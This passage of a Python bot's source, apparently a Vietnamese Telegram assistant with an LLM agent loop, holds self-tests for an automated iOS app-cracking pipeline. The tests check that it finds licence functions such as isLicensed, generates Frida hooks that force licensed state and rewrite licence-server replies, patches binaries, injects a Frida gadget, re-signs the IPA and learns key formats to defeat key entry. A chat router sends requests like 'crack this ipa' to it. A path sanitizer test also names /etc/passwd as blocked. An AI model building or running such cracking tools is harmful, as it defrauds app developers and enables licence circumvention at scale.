        for _m in re.finditer(r"Command\(([^)]*)\)", Path(__file__).read_text("utf-8")):
            for _x in re.findall(r'"([A-Za-z0-9_]+)"', _m.group(1)):
                _cmds.add(_x)
        _ids = {i.id for i in _smart.INTENTS} | {i.op for i in _smart.INTENTS}
        _ids |= set(getattr(_smart, "CMD_ALIASES", {}) or {})
        _miss = sorted(c for c in _cmds if c not in _ids
                       and c not in ("start", "help", "features", "menu", "smart"))
        check("chat-only: mọi lệnh có intent", not _miss, ",".join(_miss)[:200])

    # ── U2 · RUNTIME ENGINES ────────────────────────────────────────────────
    if _u2 is None:
        check("runtime_u2 import", False, "thiếu runtime_u2.py")
    else:
        _u2dir = Path(_tf.mkdtemp(prefix="v89_u2_"))
        try:
            _fx = Path(__file__).resolve().parent / "u2-fixtures"
            if not (_fx / "FlutterApp.app").is_dir():
                # tự sinh lại fixture (bản zip đã lọc bớt) — không để test fail oan
                _mk = Path(__file__).resolve().parent / "tools" / "make_u2_fixtures.py"
                if _mk.is_file():
                    try:
                        import subprocess as _sp
                        _sp.run([sys.executable, str(_mk)], check=False,
                                capture_output=True, timeout=120)
                    except Exception:  # noqa: BLE001
                        pass
            if not _fx.is_dir():
                check("u2 fixtures", False, "thiếu u2-fixtures/ (chạy tools/make_u2_fixtures.py)")
            else:
                _fl = _u2.engine_flutter(_fx / "FlutterApp.app", _u2dir / "fl")
                check("u2 flutter engine", bool(_fl.get("ok")), str(_fl.get("error")))
                check("u2 flutter snapshot magic",
                      any(s.get("magic_ok") for s in ((_fl.get("findings") or {}).get("snapshots") or [])))
                check("u2 flutter license string",
                      any("license" in x["s"].lower()
                          for x in ((_fl.get("findings") or {}).get("license_strings") or [])))
                _un = _u2.engine_unity(_fx / "UnityApp.app", _u2dir / "un")
                check("u2 unity metadata",
                      bool(_un.get("ok")) and ((_un.get("findings") or {}).get("version") or []) == 29)
                check("u2 unity class license",
                      "LicenseManager" in ((_un.get("findings") or {}).get("license_classes") or []))
                _sw = _u2.engine_swift(_fx / "SwiftApp.app", _u2dir / "sw")
                check("u2 swift types",
                      any(t["name"] == "LicenseVC" for t in ((_sw.get("findings") or {}).get("types") or [])))
                check("u2 swift objc bridge",
                      any(t.get("objc") == "_TtC5MyApp9LicenseVC"
                          for t in ((_sw.get("findings") or {}).get("types") or [])))
                _hm = _u2.engine_hermes(_fx / "RNApp.app", _u2dir / "hm")
                check("u2 hermes bytecode",
                      bool(_hm.get("ok")) and ((_hm.get("findings") or {}).get("bundles") or [])[0]["magic_ok"])
                _nv = _u2.engine_native(_fx / "NativeApp.app", _u2dir / "nv")
                check("u2 native xref",
                      any(x.get("xrefs") == ["0x120"] for x in ((_nv.get("findings") or {}).get("xrefs") or [])))
                _pipe = _u2.run_u2(_fx / "FlutterApp.ipa", _u2dir / "pipe")
                check("u2 pipeline từ ipa", bool(_pipe.get("ok"))
                      and Path(_pipe.get("report", "")).is_file())
                check("u2 plan có fallback",
                      any(p["step"] == "fallback_native" for p in _pipe["plan"]))
                _jsbad = _u2.js_check("function ( {")
                check("u2 js check bắt lỗi", _jsbad.get("skipped") or not _jsbad.get("ok"))
        finally:
            shutil.rmtree(_u2dir, ignore_errors=True)

    if _autocrack is None:
        check("autocrack import", False, "thiếu autocrack.py")
    else:
        _aw = Path(_tf.mkdtemp(prefix="v89_auto_"))
        try:
            import plistlib as _pl
            _sig = b"\x00" * 4
            _seg = 72 + 80
            _sz = _seg + 24
            _bin = bytearray(0x4000)
            struct.pack_into("<IiiIIII", _bin, 0, _rekit.MH_MAGIC_64,
                             _rekit.CPU_TYPE_ARM64, 0, 2, 2, _sz, 0)
            _p = 32
            struct.pack_into("<II", _bin, _p, _rekit.LC_SEGMENT_64, _seg)
            _bin[_p + 8:_p + 24] = b"__TEXT".ljust(16, b"\x00")
            struct.pack_into("<QQQQ", _bin, _p + 24, 0x100000000, 0x4000, 0, 0x4000)
            struct.pack_into("<IIII", _bin, _p + 56, 7, 5, 1, 0)
            _q = _p + 72
            _bin[_q:_q + 16] = b"__text".ljust(16, b"\x00")
            _bin[_q + 16:_q + 32] = b"__TEXT".ljust(16, b"\x00")
            struct.pack_into("<QQ", _bin, _q + 32, 0x100001000, 0x100)
            struct.pack_into("<II", _bin, _q + 48, 0x1000, 4)
            struct.pack_into("<IIIIII", _bin, 32 + _seg,
                             _rekit.LC_ENCRYPTION_INFO_64, 24, 0x1000, 0x100, 0, 0)
            _bin[0x1000:0x1008] = _rekit.ARM64_RET_FALSE
            _bin[0x1008:0x1010] = _rekit.ARM64_RET_FALSE
            _dw = Path(_tf.mkdtemp(prefix="v89_deep_"))
            _fake = _dw / "T.ipa"
            _plist = _pl.dumps({"CFBundleIdentifier": "com.x.test",
                                "CFBundleExecutable": "T",
                                "CFBundleShortVersionString": "1.0",
                                "MinimumOSVersion": "14.0"})
            with zipfile.ZipFile(_fake, "w") as _zf:
                _zf.writestr("Payload/T.app/T", bytes(_bin) + _sig +
                             b"\x00https://api.example.com/v2/device/register "
                             b"identifierForVendor license_key sea_pay_domain")
                _zf.writestr("Payload/T.app/Info.plist", _plist)
            _facts = _autocrack.probe(_fake, _aw / "probe")
            check("autocrack probe IPA", bool(_facts.get("ok")) and _facts.get("is_zip"),
                  f"enc={_facts.get('encrypted')} ep={len(_facts.get('endpoints') or [])}")
            _plan = _autocrack.build_plan(_facts, "auto")
            _ids = [x["id"] for x in _plan]
            check("autocrack plan đủ bước",
                  all(k in _ids for k in ("classify", "static", "hooks", "package")),
                  ",".join(_ids))
            _enc = dict(_facts); _enc["encrypted"] = True
            _pmap = {x["id"]: x for x in _autocrack.build_plan(_enc, "auto")}
            check("autocrack chặn patch mù khi FairPlay",
                  _pmap["static"]["run"] is False and "dump" in _pmap)
            _res = _autocrack.run(_fake, _aw / "run", mode="auto")
            _z = Path(_res.get("zip") or "")
            check("autocrack end-to-end ra zip",
                  bool(_res.get("ok")) and _z.exists() and _z.stat().st_size > 0,
                  str(_res.get("error") or "")[:80])
            check("autocrack báo cáo có kế hoạch",
                  "Kế hoạch đã chọn" in (_res.get("report") or ""))
            check("autocrack từ chối file rác",
                  _autocrack.run(_aw / "no.ipa", _aw / "x").get("ok") is False)
        finally:
            shutil.rmtree(_aw, ignore_errors=True)

    if _deep is None:
        check("deeppy import", False, "thiếu deeppy.py")
    else:
      try:
        _da = _deep.analyze(_fake, deep=True, xref_limit=40)
        check("deeppy analyze IPA", bool(_da.get("ok")) and bool((_da.get("zip") or {}).get("apps")), str(_da.get("error") or _da.get("kind")) + " / " + str(len((_da.get("zip") or {}).get("apps") or [])) + " apps; exists=" + str(_fake.exists()))
        check("deeppy report md", "BÁO CÁO PHÂN TÍCH SÂU" in _deep.report_md(_da))
        check("deeppy report json", '"ok": true' in _deep.report_json(_da).lower())
      finally:
        shutil.rmtree(_dw, ignore_errors=True)

    # ══════════════════════════════════════════════════════════════════════
    # 2.6 · REGRESSION cho 11 bug người dùng liệt kê
    #   Mục 11 (test gap): 129 PASS cũ toàn test "chạy được", không test "chặn đúng".
    #   Đây là test âm + test giá trị cụ thể, mỗi cái gắn với 1 bug đã vá.
    # ══════════════════════════════════════════════════════════════════════
    import glob as _glob2
    import tempfile as _tf2

    # #2 — sanitize phải chặn đường dẫn tuyệt đối ngoài workspace (/etc/passwd)
    _abs_blocked = False
    try:
        _sanitize_tool_args({"path": "/etc/passwd"})
    except V89Error:
        _abs_blocked = True
    check("2.6 sanitize chặn /etc/passwd", _abs_blocked)
    _abs_tilde = False
    try:
        _sanitize_tool_args({"ipa": "~/secret.ipa"})
    except V89Error:
        _abs_tilde = True
    check("2.6 sanitize chặn '~'", _abs_tilde)
    check("2.6 sanitize cho path trong workspace",
          _sanitize_tool_args({"path": str(Path(BASE) / "a.ipa")})["path"].endswith("a.ipa"))

    if _deep is not None:
        _rt = Path(_tf2.mkdtemp(prefix="v89_reg26_"))
        try:
            _mk = None
            try:
                from tools.make_test_ipa import make_ipa as _mk  # type: ignore
            except Exception:
                _mk = None
            if _mk is not None:
                _ria = _mk(_rt / "R.ipa")
                _dr = _deep.analyze(_ria, deep=True, xref_limit=10)
                _md = _deep.report_md(_dr)
                # #1 — IPA phải ra Mach-O/ObjC/Swift thật, không chỉ liệt kê zip
                check("2.6 analyze IPA có Mach-O", bool(_dr.get("macho")))
                check("2.6 analyze IPA có ObjC > 0", len(_dr.get("objc") or []) > 0,
                      str(len(_dr.get("objc") or [])))
                check("2.6 report có mục ObjC", "## ObjC" in _md)
                check("2.6 report có IPA + bundle id",
                      "## IPA" in _md and "com.x.viptrial" in _md)
                # #3 — macho_summary phải có đủ khoá cho tầng probe (autocrack)
                _sm = _dr.get("macho") or {}
                _probe_keys = [k for k in ("encrypted", "fat", "arch", "cryptid") if k not in _sm]
                check("2.6 macho_summary đủ khoá probe", not _probe_keys, ",".join(_probe_keys))
                # #4 — bản mã hoá: không được coi là file sạch
                _ria2 = _mk(_rt / "E.ipa", encrypted=True)
                _de = _deep.analyze(_ria2, deep=True)
                check("2.6 nhận ra FairPlay bật",
                      bool((_de.get("macho") or {}).get("encrypted")))
                # #6 — fallback report cho file lạ phải có nội dung
                _rnd = _rt / "rand.bin"
                _rnd.write_bytes(b"\x00\x01hello_world_marker\x00")
                _rr = _deep.analyze(_rnd, deep=True)
                _rmd = _deep.report_md(_rr)
                check("2.6 report file lạ có nhận diện", "Nhận diện nhanh" in _rmd)
                check("2.6 report file lạ có chuỗi đọc được", "hello_world_marker" in _rmd)
                # plist: đọc ra bundle id chứ không chỉ nói 'data'
                _rpl = _deep.analyze(_rt / "sub.plist") if (_rt / "sub.plist").exists() else None
                check("2.6 sniff nhận plist", _deep.sniff_blob(b"bplist00abcd", name="x.plist")["kind"] == "binary plist")
        finally:
            shutil.rmtree(_rt, ignore_errors=True)

        # #7 — mini-decoder ARM64 phải đọc đúng (mask cũ làm ldr w/cbz rơi về .word)
        _mini = getattr(_deep, "_mini_arm64")
        _cases = [
            (0xD65F03C0, "ret"),
            (0xD503201F, "nop"),
            (0x52800000, "mov w0, #0x0"),
            (0xB9400000, "ldr w0, [x0, #0x0]"),
            (0x34000000, "cbz w0"),
            (0x35000000, "cbnz w0"),
            (0x90000000, "adrp x0"),
        ]
        _bad = [f"{w:#010x}→{_mini(w, 0x1000)}" for w, _want in _cases if not _mini(w, 0x1000).startswith(_want)]
        check("2.6 mini-decoder ARM64 đúng", not _bad, "; ".join(_bad)[:140])
        check("2.6 disasm không rơi về .word",
              _mini(0xB9400000, 0) != ".word " + "0xb9400000")

        # #7b — rò rỉ temp: analyze IPA 2 lần không để lại thư mục deeppy_*
        _before = set(_glob2.glob("/tmp/deeppy_*"))
        _tmp21 = Path(_tf2.mkdtemp(prefix="v89_leak_"))
        try:
            _lp = _tmp21 / "L.ipa"
            _mk2 = None
            try:
                from tools.make_test_ipa import make_ipa as _mk2  # type: ignore
            except Exception:
                _mk2 = None
            if _mk2 is not None:
                _mk2(_lp)
                _deep.analyze(_lp, deep=True)
                _deep.analyze(_lp, deep=True)
                _after = set(_glob2.glob("/tmp/deeppy_*"))
                check("2.6 analyze dọn temp", not (_after - _before), str(len(_after - _before)))
        finally:
            shutil.rmtree(_tmp21, ignore_errors=True)

    if _autocrack is not None:
        # bước bị skip (resign trên Linux) phải là ⏭ chứ không phải ❌
        check("2.6 autocrack skip hiện ⏭",
              _autocrack._icon({"skipped": "thiếu ldid"}) == "⏭"
              and _autocrack._icon({"ok": False}) == "❌")

    # ══════════════════════════════════════════════════════════════════════
    # 2.7 · REGRESSION mục 4 — VIP AUTO (phân tích thật → hook/patch đúng đích)
    #   + ký lại IPA không cần macOS. Test cả chiều "chạy được" và chiều
    #   "phải chặn" (FairPlay thì không patch mù, sửa 1 byte thì verify fail).
    # ══════════════════════════════════════════════════════════════════════
    check("2.7 có module vip_auto (mục 4)", _vauto is not None)
    check("2.7 có module ipasign", _ipasign is not None)
    if _vauto is not None and _ipasign is not None:
        import tempfile as _tf27

        _rt27 = Path(_tf27.mkdtemp(prefix="v89_reg27_"))
        try:
            try:
                from tools.make_test_ipa import make_ipa as _mk27  # type: ignore
            except Exception:  # noqa: BLE001
                _mk27 = None
            if _mk27 is None:
                print("SKIP  2.7 (thiếu tools/make_test_ipa.py)")
            else:
                _ipa27 = _mk27(_rt27 / "V.ipa")
                _sc27 = _vauto.scan(_ipa27, _rt27 / "scan")
                check("2.7 scan đúng bundle", _sc27.get("bundle_id") == "com.x.viptrial",
                      str(_sc27.get("bundle_id")))
                check("2.7 scan thấy ObjC class", len(_sc27.get("classes") or []) >= 1)
                check("2.7 scan thấy endpoint + JWT",
                      len(_sc27.get("urls") or []) >= 1 and len(_sc27.get("jwts") or []) >= 1)
                _tg27 = _vauto.rank_targets(_sc27)
                _names27 = " ".join(str(t.get("selector") or t.get("name")) for t in _tg27)
                check("2.7 xếp hạng đúng hàm bản quyền", "isLicensed" in _names27,
                      _names27[:120])
                # cùng 1 IMP xuất hiện nhiều target → phải gộp, không patch 2 lần
                _addrs27 = [t.get("addr") for t in _tg27]
                check("2.7 gộp target trùng IMP", len(_addrs27) == len(set(_addrs27)),
                      str(_addrs27)[:100])

                _res27 = _vauto.auto_crack(_ipa27, _rt27 / "run", "UDID-27")
                check("2.7 auto_crack chạy được", bool(_res27.get("ok")),
                      str(_res27.get("error")))
                _hook27 = ""
                try:
                    _hook27 = (Path(_res27["kit"]) / "hooks" / "auto_hook.js").read_text("utf-8")
                except Exception:  # noqa: BLE001
                    _hook27 = ""
                check("2.7 hook trỏ đúng selector thật",
                      "isLicensed" in _hook27 and "VIPTrialManager" in _hook27)
                check("2.7 hook có UDID guard + bắt request",
                      "identifierForVendor" in _hook27
                      and ("NSURLSession" in _hook27 or "NSURLConnection" in _hook27))
                _pt27 = _res27.get("patch") or {}
                _pv27 = _pt27.get("patch") or {}
                check("2.7 patch vá đúng 1 chỗ (không vá mù)",
                      bool(_pt27.get("ok")) and _pv27.get("count") == 1
                      and len(_pv27.get("applied") or []) == 1,
                      f"count={_pv27.get('count')} applied={len(_pv27.get('applied') or [])}")
                check("2.7 patch có backup trước khi ghi",
                      bool(_pv27.get("backup")) and Path(str(_pv27.get("backup"))).exists(),
                      str(_pv27.get("backup")))
                check("2.7 ký lại OK + verify sạch",
                      bool((_res27.get("sign") or {}).get("verify", {}).get("ok")))
                check("2.7 ra IPA đã vá",
                      bool(_res27.get("artifact")) and Path(str(_res27["artifact"])).exists())
                check("2.7 ra zip kit", bool(_res27.get("zip"))
                      and Path(str(_res27["zip"])).exists())

                # FairPlay còn bật → tuyệt đối không patch mù
                _ipa27e = _mk27(_rt27 / "E.ipa", encrypted=True)
                _res27e = _vauto.auto_crack(_ipa27e, _rt27 / "rune", "UDID-27")
                _pe27 = _res27e.get("patch") or {}
                check("2.7 FairPlay → từ chối patch mù",
                      _pe27.get("skipped") is True and not _pe27.get("applied"),
                      str(_pe27.get("error"))[:80])

                # input rác → lỗi gọn, không crash
                _junk27 = _rt27 / "junk.ipa"
                _junk27.write_bytes(b"not a zip at all")
                _jr27 = _vauto.auto_crack(_junk27, _rt27 / "runj")
                check("2.7 file rác → lỗi gọn", _jr27.get("ok") is False)

                # ký: sửa 1 byte trong binary đã ký → verify PHẢI fail
                _sg27 = _ipasign.sign_ipa(_ipa27, _rt27 / "sign")
                check("2.7 sign_ipa verify sạch",
                      bool((_sg27.get("verify") or {}).get("ok")))
                _bin27 = None
                try:
                    with zipfile.ZipFile(_sg27["artifact"]) as _zf:
                        _n27 = [n for n in _zf.namelist()
                                if n.endswith("/VIPTrial") and "Frameworks" not in n]
                        if _n27:
                            _bin27 = _rt27 / "VIPTrial_bin"
                            _bin27.write_bytes(_zf.read(_n27[0]))
                except Exception:  # noqa: BLE001
                    _bin27 = None
                if _bin27 is not None:
                    check("2.7 verify binary đã ký = OK",
                          bool(_ipasign.verify_binary(_bin27).get("ok")))
                    _d27 = bytearray(_bin27.read_bytes())
                    _d27[0x1000] ^= 0xFF
                    _bin27.write_bytes(bytes(_d27))
                    _v27 = _ipasign.verify_binary(_bin27)
                    check("2.7 sửa 1 byte → verify fail",
                          _v27.get("ok") is False and int(_v27.get("bad_pages") or 0) >= 1,
                          str(_v27.get("error"))[:60])
        finally:
            shutil.rmtree(_rt27, ignore_errors=True)

    # router: câu tự do + có file → phải vào auto crack (không bắt gõ lệnh)
    if _smart is not None:
        _r27 = _smart.route("crack file ipa này đi", has_file=True, file_name="App.ipa")
        check("2.7 router: 'crack file ipa này đi' → autocrack",
              _r27.get("op") == "autocrack", str(_r27.get("op")))
        _r27b = _smart.route("帮我破解这个ipa", has_file=True, file_name="App.ipa")
        check("2.7 router hiểu tiếng Trung", _r27b.get("op") == "autocrack",
              str(_r27b.get("op")))
        _r27c = _smart.route("crack this ipa", has_file=True, file_name="App.ipa")
        check("2.7 router hiểu tiếng Anh", _r27c.get("op") == "autocrack",
              str(_r27c.get("op")))
    _tool_names27 = [t.get("name") for t in TOOL_SPECS]
    check("2.7 agent có tool vip_auto_crack + vip_sign_ipa",
          "vip_auto_crack" in _tool_names27 and "vip_sign_ipa" in _tool_names27)

    # ══════════════════════════════════════════════════════════════════════
    # U1 · UNIVERSAL ENGINE
    # ══════════════════════════════════════════════════════════════════════
    check("U1 có module universal.py", _u1 is not None,
          "thiếu universal.py" if _u1 is None else f"v{_u1.VERSION}")
    _u1_names = ("u1_scan", "u1_crack", "u1_hooks", "u1_inject")
    check("U1 agent có 4 tool", all(n in _tool_names27 for n in _u1_names),
          str([n for n in _u1_names if n not in _tool_names27]))
    if _u1 is not None:
        _fh = {"bundle_id": "com.x", "primary_runtime": "unity",
               "runtimes": {"unity": {"score": 5, "evidence": []}},
               "jailbreak_words": ["frida"], "urls": [], "encrypted": False,
               "chained_fixups": True, "header_room": 32}
        _hs = _u1.gen_hooks(_fh)
        check("U1 sinh hook theo runtime", "hook_unity.js" in _hs, str(list(_hs)))
        _chk = _u1.js_check(_hs["u1_all.js"])
        check("U1 hook JS cú pháp sạch", _chk.get("ok") is True, str(_chk.get("error"))[:80])
        _pl = {x["id"]: x for x in _u1.plan_strategies(_fh)}
        check("U1 ma trận có fallback no_inject", "no_inject" in _pl)
        _ple = {x["id"]: x for x in _u1.plan_strategies(dict(_fh, encrypted=True))}
        check("U1 FairPlay → skip inject", not _ple["inject_gadget"]["ok"])

    # ══════════════════════════════════════════════════════════════════════
    # 2.8 · KEYBYPASS (vượt ô nhập key) + CHÈN GADGET THẬT + CodeResources
    #   Test cả chiều "chạy được" và chiều "phải chặn".
    # ══════════════════════════════════════════════════════════════════════
    check("2.8 có module keybypass", _keybypass is not None, "thiếu keybypass.py")
    check("2.8 có module dylibinject", _dylibinject is not None, "thiếu dylibinject.py")
    check("4.6 có module owngate_engine", _owngate is not None, "thiếu owngate_engine.py")
    if (_keybypass is not None and _dylibinject is not None
            and _vauto is not None and _ipasign is not None):
        import tempfile as _tf28

        _rt28 = Path(_tf28.mkdtemp(prefix="v89_reg28_"))
        try:
            # ── keybypass: 4 tầng, học khoá từ app, học mẫu key ──
            _sc28 = {"strings": ["isLicensed", "license_status", "is_vip", "expire_at",
                                 '"valid":', "AIM-1D-XXXXXX-XXXXXXX"],
                     "urls": ["https://api.demo.com/v1/license/verify"]}
            _tg28 = [{"type": "objc", "class": "VIPTrialManager",
                      "selector": "- isLicensed", "ret": "bool", "kind": "bool"}]
            _b28 = _keybypass.build_bypass_js(_sc28, _tg28, "com.demo.vip")
            _js28 = _b28["js"]
            check("2.8 JS có đủ 4 tầng + FORMAT",
                  all(k in _js28 for k in ("installResponseRewrite", "forceState",
                                           "forceUI", "installFormatBypass")),
                  str(_b28.get("stats"))[:80])
            check("2.8 JS 4 tầng không cần target ObjC (app Swift/Flutter vẫn ăn)",
                  _keybypass.js_sanity(_keybypass.build_bypass_js(
                      {"strings": [], "urls": []}, [], "x.y")["js"])["ok"] is True)
            _chk28 = _keybypass.js_sanity(_js28)
            check("2.8 JS sanity sạch", _chk28["ok"] is True, str(_chk28.get("issues"))[:120])
            check("2.8 sanity bắt được JS hỏng",
                  _keybypass.js_sanity("function(){")["ok"] is False)
            _kf28 = _keybypass.learn_key_templates({"strings": _sc28["strings"]})
            check("2.8 học mẫu key app bắt nhập",
                  "AIM-1D-XXXXXX-XXXXXXX" in _kf28["templates"]
                  and bool(_kf28["keys"])
                  and re.fullmatch(_kf28["regex"], _kf28["keys"][0]) is not None,
                  str(_kf28.get("keys"))[:60])
            check("2.8 strings rác → không bịa mẫu key",
                  _keybypass.learn_key_templates({"strings": ["hello", "abc"]})["templates"] == [])

            # ── end-to-end: IPA giả → patch + hook + chèn gadget + ký lại ──
            try:
                from tools.make_test_ipa import make_ipa as _mk28  # type: ignore
            except Exception:  # noqa: BLE001
                _mk28 = None
            if _mk28 is not None:
                _ipa28 = _mk28(_rt28 / "V.ipa")
                _work28 = _rt28 / "run"
                _gc = _work28 / "gadget_cache"
                _gc.mkdir(parents=True, exist_ok=True)
                # seed gadget giả >1MB để không phải tải mạng lúc test
                (_gc / "frida-gadget-17.2.9-ios-universal.dylib").write_bytes(
                    b"\xcf\xfa\xed\xfe" + b"\0" * (1_200_000))
                _res28 = _vauto.auto_crack(_ipa28, _work28, "UDID-28")
                check("2.8 auto_crack chạy xong", bool(_res28.get("ok")),
                      str(_res28.get("error"))[:100])
                check("2.8 hook_ready = true (gadget đã chèn được)",
                      _res28.get("hook_ready") is True,
                      str((_res28.get("inject") or {}).get("error"))[:80])
                _art28 = _res28.get("artifact") or ""
                check("2.8 có IPA thành phẩm", bool(_art28) and Path(_art28).exists())
                if _art28 and Path(_art28).exists():
                    import zipfile as _zf28
                    with _zf28.ZipFile(_art28, "r") as _z:
                        _names28 = _z.namelist()
                        _app28 = [n for n in _names28 if n.endswith("Info.plist")
                                  and "Frameworks" not in n]
                        check("2.8 IPA có FridaGadget.dylib",
                              any(n.endswith("Frameworks/FridaGadget.dylib")
                                  for n in _names28))
                        check("2.8 IPA có auto_hook.js",
                              any(n.endswith("Frameworks/auto_hook.js")
                                  for n in _names28))
                        check("2.8 IPA có _CodeSignature/CodeResources (lỗi 2.7)",
                              any(n.endswith("_CodeSignature/CodeResources")
                                  for n in _names28))
                        if _app28:
                            _ex28 = _z.read(_app28[0])
                            import plistlib as _pl28
                            _exe28 = (_pl28.loads(_ex28) or {}).get("CFBundleExecutable", "")
                            _bin28 = [n for n in _names28
                                      if n.endswith("/" + str(_exe28))
                                      and "Frameworks" not in n]
                            if _bin28:
                                _bd28 = _z.read(_bin28[0])
                                _ii28 = _dylibinject.read_commands(_bd28)
                                check("2.8 binary chính có LC_LOAD_DYLIB gadget",
                                      any("FridaGadget" in x for x in
                                          _dylibinject._existing_dylibs(_ii28["cmds"])))
                # chèn gadget chặn đúng: path tương đối + FairPlay
                _badi28 = _dylibinject.inject_into_slice(
                    b"\x00" * 64, "@executable_path/Frameworks/FridaGadget.dylib")
                check("2.8 inject binary rác → lỗi gọn", not _badi28.get("ok"))
                _badp28 = _dylibinject.inject_dylib(_rt28 / "nope", "relative/x.dylib")
                check("2.8 path không @executable_path → từ chối",
                      not _badp28.get("ok"))
            else:
                print("SKIP  2.8 end-to-end (thiếu tools/make_test_ipa.py)")
        finally:
            shutil.rmtree(_rt28, ignore_errors=True)

    if with_build:
        import tempfile

        async def _build_test() -> None:
            tmp = Path(tempfile.mkdtemp(prefix="v89_selftest_"))
            try:
                src = tmp / "main.cpp"
                src.write_text(TEMPLATE_CPP_OVERLAY, "utf-8")
                if not _which("x86_64-w64-mingw32-g++"):
                    print("SKIP  compile template (thiếu mingw)")
                    return
                res = await compile_project(tmp, "cpp", "exe", "main.cpp", [])
                size = res.artifact.stat().st_size if (res.ok and res.artifact) else 0
                check("compile template cpp → exe", bool(res.ok and size > 0),
                      human_bytes(size) if size else truncate(res.log_text, 200))
            finally:
                shutil.rmtree(tmp, ignore_errors=True)

        asyncio.run(_build_test())

    print(f"\n=== {ok} PASS / {fail} FAIL ===")
    return 0 if fail == 0 else 1




# ═══════════════════════════════════════════════════════════════════════════════
# 32. [VIP-INTEGRATION] AGENT LOOP MỚI
#     llm.py + tools.py + memory.py + compact.py + format.py + routing.py +
#     downloader.py + iparev.py  (không xoá gì của code cũ — chỉ thêm nhánh mới)
# ═══════════════════════════════════════════════════════════════════════════════
VIP_PROMPTS_DIR = Path(__file__).resolve().parent / "prompts"
VIP_MAX_ROUNDS = env_int("VIP_MAX_ROUNDS", 6)
VIP_TURN_DEADLINE = env_int("VIP_TURN_DEADLINE", 120)
VIP_EDIT_MIN_GAP = 1.5
_VIP_PROMPT_CACHE: Dict[str, Any] = {"mtime": 0.0, "text": ""}
VIP_RUNNING: Dict[int, "asyncio.Task[Any]"] = {}     # chat_id → task đang chạy (/stop)


def vip_modules_ready() -> bool:
    return all(m is not None for m in (
        vip_llm, vip_tools, vip_memory, vip_compact, vip_format, vip_routing,
        vip_downloader, vip_iparev,
    ))


def vip_default_effort() -> str:
    e = str(REASONING_EFFORT or "medium").strip().lower()
    return e if e in ("low", "medium", "high") else "medium"


def vip_system_prompt() -> str:
    """Đọc prompts/prompt-custom.json (cache theo mtime); fallback .txt; fallback cũ."""
    path = VIP_PROMPTS_DIR / "prompt-custom.json"
    try:
        mtime = path.stat().st_mtime
        if mtime != _VIP_PROMPT_CACHE.get("mtime") or not _VIP_PROMPT_CACHE.get("text"):
            data = json.loads(path.read_text("utf-8"))
            text = str(data.get("text") or "").strip()
            if text:
                _VIP_PROMPT_CACHE["text"] = text
                _VIP_PROMPT_CACHE["mtime"] = mtime
    except Exception:  # noqa: BLE001
        log.debug("không đọc được prompt-custom.json", exc_info=True)
    if not _VIP_PROMPT_CACHE.get("text"):
        txt = VIP_PROMPTS_DIR / "prompt-custom.txt"
        with contextlib.suppress(Exception):
            _VIP_PROMPT_CACHE["text"] = txt.read_text("utf-8").strip()
    return _VIP_PROMPT_CACHE.get("text") or chat_system_prompt()


def vip_cap_model(tier: str) -> str:
    """Model dùng để tra context window khi nén."""
    if tier == "think":
        return THINK_MODEL or OPENROUTER_THINK_MODEL or "deepseek-reasoner"
    return FAST_MODEL or OPENROUTER_FAST_MODEL or "llama-3.3-70b-versatile"


async def vip_edit_status(chat_id: int, message_id: int, text: str,
                          state: Dict[str, Any]) -> None:
    """Edit tin trạng thái, cách nhau tối thiểu 1.5s để tránh 429."""
    now = time.time()
    if now - float(state.get("last_edit") or 0.0) < VIP_EDIT_MIN_GAP:
        return
    state["last_edit"] = now
    with contextlib.suppress(Exception):
        await bot.edit_message_text(chat_id=chat_id, message_id=message_id,
                                    text=truncate(text, 3900))


def _vip_assistant_msg(content: str, calls: List[Dict[str, Any]]) -> Dict[str, Any]:
    return {
        "role": "assistant",
        "content": content or "",
        "tool_calls": [{
            "id": c.get("id") or f"call_{i}",
            "type": "function",
            "function": {
                "name": c.get("name") or "",
                "arguments": json.dumps({"args": c.get("arguments") or []},
                                        ensure_ascii=False),
            },
        } for i, c in enumerate(calls)],
    }


def _vip_clean_history(hist: Sequence[Dict[str, Any]]) -> List[Dict[str, str]]:
    """Chỉ giữ user/assistant (bỏ tool message mồ côi khỏi history gửi lại LLM)."""
    out: List[Dict[str, str]] = []
    for m in hist or []:
        role = str(m.get("role") or "")
        if role not in ("user", "assistant"):
            continue
        out.append({"role": role, "content": str(m.get("content") or "")})
    return out


async def vip_handle_chat(message: Message, text: str,
                          history: Optional[List[Dict[str, str]]] = None) -> bool:
    """Chat thường qua pipeline mới. Trả True nếu đã trả lời xong."""
    if not vip_modules_ready():
        return False
    chat_id = message.chat.id
    uid = message.from_user.id
    cid = str(chat_id)
    st = vip_memory.store()
    try:
        await st.init()
    except Exception:  # noqa: BLE001
        log.warning("vip memory init lỗi", exc_info=True)
        return False

    label = vip_routing.classify(text)
    tier = vip_routing.tier_for(label, text)
    prefs = await st.get_prefs(cid)
    effort = prefs.get("effort") or vip_default_effort()
    quiet = bool(prefs.get("quiet"))
    model_hint = prefs.get("model") or vip_cap_model(tier)

    # system prompt + persona + facts
    sys_prompt = vip_system_prompt()
    persona = await st.get_fact(cid, "_persona")
    if persona:
        extra = await st.get_persona(cid, persona)
        if extra:
            sys_prompt += f"\n\n# PERSONA: {persona}\n{extra}"
    facts = {k: v for k, v in (await st.facts(cid)).items() if not str(k).startswith("_")}
    if facts:
        rows = list(facts.items())[:30]
        sys_prompt += "\n\n# FACTS (người dùng đã dặn nhớ)\n" + "\n".join(
            f"- {k}: {v}" for k, v in rows)

    hist = _vip_clean_history(await st.get(chat_id, 20) or history or [])
    messages: List[Dict[str, Any]] = (
        [{"role": "system", "content": sys_prompt}] + hist
        + [{"role": "user", "content": text}]
    )
    messages, compacted = vip_compact.compact(messages, sys_prompt, model_hint)

    names = vip_routing.skills_for(label) or []
    if not names and label in ("rea", "crack", "plist", "macho", "elf"):
        await send_plain(chat_id,
                         "Chưa có skill phù hợp, cần thêm skills/<tên>/run.py + SKILL.md")
        return True
    schemas = vip_tools.tool_schemas(names) if names else []

    status = await bot.send_message(chat_id, "⏳ đang suy nghĩ…")
    state: Dict[str, Any] = {"last_edit": 0.0}
    if compacted:
        with contextlib.suppress(Exception):
            await bot.send_message(chat_id, "Đã tóm tắt lịch sử cũ để giữ ngữ cảnh.")

    turn_id = uuid.uuid4().hex[:8]
    deadline = time.time() + VIP_TURN_DEADLINE
    reply: Dict[str, Any] = {}
    final_text = ""
    steps_used = 0
    cur_task = asyncio.current_task()
    if cur_task is not None:
        VIP_RUNNING[chat_id] = cur_task

    try:
        for step in range(1, VIP_MAX_ROUNDS + 1):
            if time.time() > deadline:
                break
            steps_used = step
            try:
                reply = await vip_llm.achat(messages, tools=schemas or None,
                                            effort=effort, tier=tier,
